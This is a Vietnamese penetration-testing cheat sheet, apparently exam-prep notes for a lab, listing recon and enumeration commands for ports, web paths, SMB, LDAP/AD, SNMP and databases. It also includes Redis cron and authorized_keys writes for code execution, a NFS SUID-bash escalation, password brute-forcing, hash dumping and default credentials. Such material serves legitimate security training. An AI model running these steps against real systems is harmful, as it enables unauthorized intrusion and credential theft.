# 01. RECON TỔNG HỢP - CHUỖI LỆNH PHÁT HIỆN

> Mục tiêu: quét hết cổng TCP/UDP, nhận diện version, dịch vụ, đường dẫn ẩn, share, user, credential.
> Không enum vhost, không enum subdomain. Tập trung: **all ports + path + service + credential reuse**.

## 1. Chuẩn bị biến và thư mục

```bash
export IP=192.168.88.132
export RHOST=$IP
mkdir -p /home/kali/OnThi_2026/notes/scans_$IP
cd /home/kali/OnThi_2026/notes/scans_$IP
```

## 2. Network discovery

```bash
ip a; ip route; cat /etc/resolv.conf; cat /etc/hosts
arp-scan -l
fping -a -g 192.168.88.0/24 2>/dev/null
nmap -sn 192.168.88.0/24 -oG hosts.txt
grep -E 'Up|open' hosts.txt
```

## 3. Full TCP scan (bắt buộc)

```bash
nmap -Pn -n -p- --min-rate 3000 -T4 -oN all_tcp.txt $IP
nmap -Pn -n -p- --min-rate 3000 -T4 -oA all_tcp $IP
```

Lấy danh sách port mở và scan version/script:

```bash
ports=$(grep -oP '\d+(?=/open)' all_tcp.nmap | sort -n | paste -sd,)
echo $ports
nmap -Pn -n -p$ports -sCV -O --version-all \
  --script default,vuln -oA services $IP
```

Nếu scan `-sCV` chậm, chia nhỏ:

```bash
nmap -Pn -n -p$ports -sV --version-light -oN versions.txt $IP
nmap -Pn -n -p$ports --script vuln -oN vuln.txt $IP
```

## 4. UDP scan

```bash
nmap -Pn -sU --top-ports 100 -sV --version-light -oA udp_top $IP
nmap -Pn -sU -p 53,67,68,69,111,123,137,138,139,161,162,500,514,520,623,1434,1900,4500,5353 -sV -oN udp_common.txt $IP
```

UDP hay có: SNMP 161, NFS 111, TFTP 69, DNS 53, NTP 123, IKE 500/4500, NetBIOS 137/138, mDNS 5353.

## 5. Nmap NSE theo dịch vụ

```bash
# HTTP
nmap -Pn -p80,443,8000,8080,8081,8088,8888,3000,5000,8008,8090,8181 \
  --script http-title,http-headers,http-methods,http-enum,http-git,http-shellshock,http-vuln-cve2021-41773,http-vuln-cve2021-42013 \
  -sV $IP

# SMB
nmap -Pn -p139,445 --script smb-os-discovery,smb-enum-shares,smb-enum-users,smb-security-mode,smb2-security-mode,smb-vuln-ms17-010,smb-vuln-cve2009-3103 $IP

# LDAP / AD
nmap -Pn -p389,636,3268,3269 --script ldap-rootdse,ldap-search $IP

# FTP
nmap -Pn -p21 --script ftp-anon,ftp-bounce,ftp-vsftpd-backdoor $IP

# MySQL / MSSQL
nmap -Pn -p3306 --script mysql-empty-password,mysql-info $IP
nmap -Pn -p1433 --script ms-sql-info,ms-sql-empty-password $IP

# SSH
nmap -Pn -p22 --script ssh-auth-methods,ssh-hostkey $IP

# SNMP
nmap -Pn -sU -p161 --script snmp-info,snmp-interfaces,snmp-processes,snmp-sysdescr $IP

# NFS
nmap -Pn -p111,2049 --script nfs-ls,nfs-showmount,nfs-statfs $IP

# RDP
nmap -Pn -p3389 --script rdp-enum-encryption,rdp-ntlm-info $IP

# Redis / Memcached
nmap -Pn -p6379 --script redis-info $IP
nmap -Pn -p11211 --script memcached-info $IP
```

Tìm script phù hợp:

```bash
ls /usr/share/nmap/scripts | grep -i -E 'http|smb|ldap|ftp|snmp|nfs|redis|rdp'
nmap --script-help <script>
```

## 5.1 Bảng port -> dịch vụ -> hướng kiểm tra

| Port | Dịch vụ | Hướng kiểm tra |
|---|---|---|
| 21 | FTP | anonymous, creds, hydra, file upload |
| 22 | SSH | banner, keys, hydra, `nxc ssh` |
| 23 | Telnet | default creds, command injection |
| 25/587 | SMTP | user enum (VRFY), open relay |
| 53 | DNS | zone transfer, DNS enum (nếu cần) |
| 80/443/8080/8081/8088/8090/8181/8888 | HTTP(S) | whatweb, gobuster, CVE web, source/JS |
| 88/464 | Kerberos | AD, AS-REP, Kerberoast, clock sync |
| 111/2049 | NFS | `showmount -e`, `no_root_squash` |
| 135/139/445 | SMB/RPC | `nxc smb`, shares, users, SMB signing, relay |
| 161/162 | SNMP | `snmpwalk -c public`, creds |
| 389/636/3268/3269 | LDAP/AD | `nxc ldap`, ldapsearch, BloodHound, ADCS |
| 1433 | MSSQL | `nxc mssql`, `xp_cmdshell`, sa creds |
| 3306 | MySQL | `nxc mysql`, root creds, UDF |
| 3389 | RDP | creds, `nxc rdp`, xfreerdp |
| 5432 | PostgreSQL | psql, creds |
| 5900 | VNC | password, vncviewer |
| 5985/5986 | WinRM | `nxc winrm`, evil-winrm |
| 6379 | Redis | unauth, config set dir/dbfilename |
| 8080/8180/8000 | Tomcat/Jenkins/Web | manager, CVE, console |
| 9090/9091 | Webmin/Portainer/Grafana | default creds, CVE |
| 11211 | Memcached | `memcached-info`, keys |
| 27017 | MongoDB | unauth, `mongosh` |

## 6. Web enumeration (không vhost/subdomain)

### 6.1 Fingerprint

```bash
whatweb -a 3 http://$IP
whatweb -a 3 https://$IP --no-errors
curl -skI http://$IP
curl -sk http://$IP | head -100
curl -sk http://$IP/robots.txt
curl -sk http://$IP/sitemap.xml
curl -sk http://$IP/.git/HEAD
curl -sk http://$IP/.env
curl -sk http://$IP/server-status
nikto -h http://$IP -C all -o nikto.txt
```

Kiểm tra header, cookie, framework, version:

```bash
curl -skI http://$IP | tee headers.txt
curl -sk http://$IP | grep -oiE 'wp-content|wp-includes|drupal|joomla|next|react|laravel|flask|django|php|apache|nginx|iis|tomcat|jenkins|gitlab|grafana|roundcube|craft|wordpress|generator[^>]*' | sort -u
```

### 6.2 Directory/file brute force

```bash
WORD=/usr/share/dirb/wordlists/common.txt
BIG=/usr/share/dirb/wordlists/big.txt
gobuster dir -u http://$IP -w $WORD \
  -x php,html,txt,bak,old,zip,tar,gz,js,json,xml,config,inc,php.bak,php~ \
  -t 30 -o gobuster.txt

ffuf -u http://$IP/FUZZ -w $WORD \
  -e .php,.bak,.old,.txt,.zip,.tar.gz,.js,.json,.xml,.config \
  -fc 404 -t 30 -o ffuf.json

feroxbuster -u http://$IP -w $BIG -x php,txt,bak,zip,js,json -t 30 -o ferox.txt
```

Wordlist khác:
- `/usr/share/dirb/wordlists/small.txt`
- `/usr/share/dirb/wordlists/big.txt`
- `/usr/share/dirbuster/wordlists/directory-list-2.3-small.txt`
- `/usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt`

### 6.3 Các file/path ưu tiên kiểm tra

```
/robots.txt
/sitemap.xml
/.git/HEAD
/.git/config
/.env
/.env.bak
/config.php
/config.php.bak
/config.php.txt
/wp-config.php.bak
/wp-config.php~
/db.sql
/backup.zip
/backup.tar.gz
/www.zip
/source.zip
/admin
/administrator
/backend
/api
/api/v1
/api/v2
/docs
/swagger
/swagger.json
/openapi.json
/phpinfo.php
/info.php
/server-status
```

Khi tìm thấy file backup/config: tải về, `cat`, `grep -i -E 'pass|user|key|secret|token|db_'`.

### 6.4 Source code / JS

```bash
curl -sk http://$IP/ | grep -oE 'src="[^"]+\.js[^"]*"' | sort -u
# tải từng file JS rồi grep endpoint
curl -sk http://$IP/static/app.js | tee app.js
grep -oiE '"/[a-zA-Z0-9_./?=&-]+"|fetch\([^)]*\)|axios\.[a-z]+\([^)]*\)|/api/[a-zA-Z0-9_/-]+' app.js | sort -u
```

Tìm thêm path từ JS/HTML rồi đưa vào wordlist để ffuf/gobuster:

```bash
grep -rhoE '/[a-zA-Z0-9_./-]+' app.js | sort -u > paths.txt
ffuf -u http://$IP/FUZZ -w paths.txt -fc 404
```

### 6.5 WordPress

```bash
wpscan --url http://$IP/blog/ -e ap,p,cb,dbe,bf,u --plugins-detection mixed -o wpscan.txt
wpscan --url http://$IP/blog/ --enumerate u --passwords /usr/share/wordlists/rockyou.txt
```

- `ap` all plugins, `p` popular plugins, `cb` config backups, `dbe` DB exports, `bf` backup folders, `u` users.
- Kiểm tra `wp-config.php.bak`, `wp-content/plugins/<plugin>/`, version plugin -> `searchsploit`.
- Không có API token thì wpscan vẫn chạy nhưng chậm/giới hạn; dùng `--plugins-detection mixed`.

### 6.6 Drupal / Joomla / CMS khác

```bash
# Drupal
droopescan scan drupal -u http://$IP 2>/dev/null
# Joomla
joomscan -u http://$IP 2>/dev/null
# Các CMS khác: RiteCMS, WBCE, Chamilo, Codiad, GetSimple, Backdrop...
whatweb -a 3 http://$IP
searchsploit <cms name> <version>
```

### 6.7 S3 bucket / cloud lộ trong source

```bash
# Tìm URL S3 trong HTML/JS
grep -rhoE 'https?://[a-zA-Z0-9.-]+\.s3[.-][a-zA-Z0-9.-]+\.amazonaws\.com[^"'"'"' ]*' . | sort -u
# Liệt kê bucket
curl -s "https://BUCKET.s3.amazonaws.com/"
curl -s "https://BUCKET.s3.amazonaws.com/?list-type=2"
# Tải file nhạy cảm
curl -s "https://BUCKET.s3.amazonaws.com/.env"
curl -s "https://BUCKET.s3.amazonaws.com/Notice.txt"
```

Nếu có `aws` CLI: `aws s3 ls s3://BUCKET --no-sign-request`.

### 6.8 API / GraphQL

```bash
curl -sk http://$IP/api
curl -sk http://$IP/api/v1
curl -sk http://$IP/graphql
curl -sk -X POST http://$IP/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__typename}"}'
```

- GraphQL: thử introspection `{"query":"{__schema{types{name fields{name}}}}"}`.
- Tìm hidden mutation/field trong schema.
- Swagger/OpenAPI: tải `/swagger.json`, `/openapi.json`, `/api-docs`.

## 7. SMB / Windows recon

```bash
nxc smb $IP
nxc smb $IP -u '' -p '' --shares --users --groups --pass-pol
nxc smb $IP -u guest -p '' --shares
smbclient -L //$IP -N
smbmap -H $IP -R
enum4linux -a $IP | tee enum4linux.txt
rpcclient -U '' -N $IP -c 'enumdomusers; enumdomgroups; querydominfo; getdompwinfo'
rpcclient -U 'user%pass' $IP -c 'enumdomusers; enumdomgroups; querydispinfo'
impacket-lookupsid $IP 2>&1 | tee lookupsid.txt
```

- `nxc smb` cho biết SMB signing, OS build, domain, null session.
- `--shares` xem quyền READ/WRITE.
- Tải toàn bộ share đọc được: `smbclient //$IP/share -N -c 'recurse ON; prompt OFF; mget *'`.
- Kiểm tra file trong share: note.txt, config, backup, script, `.kdbx`, `.zip`, `.pdf`, `mount.cifs`, `*.bat`, `*.ps1`.

## 8. FTP

```bash
nxc ftp $IP
nxc ftp $IP -u anonymous -p ''
ftp $IP
# trong ftp: anonymous / (blank); ls; pwd; mget *
wget -r ftp://anonymous:anonymous@$IP/ 2>/dev/null
hydra -l anonymous -p '' ftp://$IP
```

- Thử anonymous, user `ftp`, `student`, `admin`.
- Tìm file `.log`, backup, script, config, public key.

## 9. NFS

```bash
showmount -e $IP
nmap -Pn -p111,2049 --script nfs-showmount,nfs-ls $IP
mkdir -p /mnt/nfs_$IP
mount -t nfs $IP:/share /mnt/nfs_$IP -o nolock
ls -la /mnt/nfs_$IP
```

- Kiểm tra `no_root_squash`: nếu có, copy `/bin/bash` vào share, `chmod +s`, chạy trên target.
- Đọc file credentials, backup, SSH key, script.
- Nếu mount bị từ chối, thử `-o vers=3,nolock`.

## 10. SNMP

```bash
snmpwalk -v2c -c public $IP
snmpwalk -v1 -c public $IP
snmp-check $IP
onesixtyone -c /usr/share/wordlists/rockyou.txt $IP 2>/dev/null
```

- Tìm community string: `public`, `private`, `cisco`, `manager`.
- Grep output: `grep -i -E 'pass|user|community|key|secret|token'`.
- SNMP có thể lộ tài khoản/mật khẩu trong `extend`, `nsExtendOutput`, script monitor.

## 11. Redis / Memcached / DB

### Redis (6379)

```bash
redis-cli -h $IP
> info
> keys *
> get <key>
> config get dir
> config get dbfilename
> config set dir /var/spool/cron
> config set dbfilename root
> set x "\n* * * * * /bin/bash -c '...'\n"
> save
```

Hoặc ghi `authorized_keys`:
```bash
redis-cli -h $IP config set dir /root/.ssh
redis-cli -h $IP config set dbfilename authorized_keys
redis-cli -h $IP set x "ssh-rsa AAAA... kali"
redis-cli -h $IP save
```

### MySQL / MariaDB

```bash
mysql -h $IP -u root -p
mysql -h $IP -u root -p -e 'show databases; select user,host,password from mysql.user;'
nxc mysql $IP -u root -p ''
hydra -l root -P /usr/share/wordlists/rockyou.txt mysql://$IP
```

### MSSQL

```bash
nxc mssql $IP -u sa -p ''
impacket-mssqlclient domain/user:pass@$IP -windows-auth
# SQL: xp_cmdshell
```

### PostgreSQL

```bash
psql -h $IP -U postgres
```

## 12. LDAP / AD recon

```bash
nxc ldap $IP
nxc ldap $IP -u user -p pass --users --groups --computers --pass-pol
nxc smb $IP -u user -p pass --shares
nxc ldap $IP -u user -p pass --trusted-for-delegation --admin-count
nxc ldap $IP -u user -p pass -M adcs
nxc ldap $IP -u user -p pass -M badsuccessor
nxc ldap $IP -u user -p pass -M laps

ldapsearch -x -H ldap://$IP -D "user@domain.local" -w 'pass' \
  -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName memberOf description
```

BloodHound:

```bash
bloodhound-python -u user -p pass -d domain.local -ns $DC -c All
# hoặc
nxc ldap $DC -u user -p pass --bloodhound --collection All --dns-server $DC
```

- Thu thập: users, groups, computers, trusts, GPO, OUs, ACLs, sessions.
- Chạy `bloodhound` GUI (nếu cần) hoặc phân tích file JSON.

## 13. WinRM / RDP / VNC

```bash
nxc winrm $IP -u user -p pass
nxc rdp $IP -u user -p pass
evil-winrm -i $IP -u user -p pass
evil-winrm -i $IP -u user -H <NTHASH>
xfreerdp3 /v:$IP /u:user /p:pass /cert:ignore +clipboard
xfreerdp3 /v:$IP /u:user /p:pass /drive:kali,/home/kali/OnThi_2026
vncviewer $IP::5900
```

## 14. Bảng quyết định: thấy gì -> làm gì

| Phát hiện | Hướng kiểm tra |
|---|---|
| Apache/Nginx + PHP lạ, version cũ | Web CVE, LFI, upload, backup config, `php://filter` |
| WordPress | `wpscan -e ap,p,cb,dbe,bf,u`, plugin version, `wp-config.php.bak` |
| Drupal | `droopescan`, Drupalgeddon2, module vuln |
| Joomla | `joomscan`, CVE-2023-23752, admin template |
| Next.js/React | CVE-2025-29927, CVE-2025-55182 React2Shell, source map |
| IIS + ASP.NET | CVE-2026-142748 NemesIIS, ASP.NET error, `web.config` |
| Tomcat | manager default `tomcat:s3cret`, WAR upload, CVE-2025-24813 |
| Jenkins | CLI CVE-2024-23897, script console, credentials |
| GitLab | CVE-2026-85706 file read, public project, secrets |
| Roundcube | CVE-2025-49113 (post-auth), version |
| Craft CMS | CVE-2025-32432 unauth RCE |
| PHP-CGI trên Windows | CVE-2024-4577 |
| SMB share đọc được | Tải hết file, grep credential, note.txt, script |
| SMB signing off | NTLM relay, CVE-2025-33073 |
| NFS `no_root_squash` | SUID bash, đọc file, credential |
| SNMP public | `snmpwalk`, grep pass/user |
| Redis không auth | Ghi cron/authorized_keys, RCE |
| LDAP/AD | BloodHound, ADCS, Kerberoast, AS-REP, BadSuccessor |
| Windows service lạ | `sc qc`, path unquoted, ACL, DLL |
| Windows user có `SeImpersonate` | GodPotato/PrintSpoofer -> SYSTEM |
| Kernel Linux cũ/mới | CopyFail, DirtyFrag, DirtyClone, Fragnesia, CVE-2024-1086 |
| Windows build mới | RoguePlanet, TrustedHive, Dark Elevator, afd.sys, ALPC |
| `sudo -l` có tar/find/nano/... | GTFOBins |
| Capabilities lạ | `cap_dac_override`, `cap_setuid`, `cap_chown`, `cap_dac_read_search` |

## 15. Ghi chú nhanh

- Luôn lưu output: `-oA`/`-oN`, `tee`.
- Luôn thử `http://IP` và `https://IP` (nếu có 443).
- Đừng quên UDP (SNMP/NFS/TFTP).
- Đừng quên các port cao (8080, 8081, 8088, 8090, 8181, 8888, 9000, 9090, 10000, 2049, 5985, 5986, 3389, 5900).
- Sau khi có credential: thử lại toàn bộ dịch vụ (SSH, SMB, WinRM, RDP, FTP, DB, web admin, AD).
- Credential reuse là chìa khóa của đề nhiều máy.
